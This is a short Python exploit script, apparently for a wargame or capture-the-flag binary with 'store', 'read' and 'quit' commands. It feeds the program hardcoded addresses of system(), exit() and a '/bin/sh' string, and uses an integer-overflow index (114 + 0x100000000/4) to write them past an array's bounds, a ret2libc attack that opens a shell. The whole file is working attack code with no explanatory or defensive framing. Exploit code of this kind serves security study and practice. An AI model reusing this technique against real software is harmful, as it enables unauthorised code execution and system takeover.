import sys
import time

system_addr   = "4159090384"  # 0xf7e6aed0
exit_addr     = "4158949232"  # 0xf7e5eb70
binSh_addr    = "4160264172"  # 0xf7f897ec

def writeNSleep(s):
    sys.stdout.write(s)
    sys.stdout.write("\n")
    sys.stdout.flush()
    time.sleep(0.1)

writeNSleep("store")
writeNSleep(system_addr)
writeNSleep("1073741938") 

#114 + (0x100000000 / 4) = 114 + 1073741824 = 1073741938
#1073741938 % 3 = 1

writeNSleep("store")
writeNSleep(exit_addr)
writeNSleep("115")

writeNSleep("store")
writeNSleep(binSh_addr)
writeNSleep("116")

for i in range(110, 120):
    writeNSleep("read")
    writeNSleep(str(i))

sys.stdout.write("quit\n")
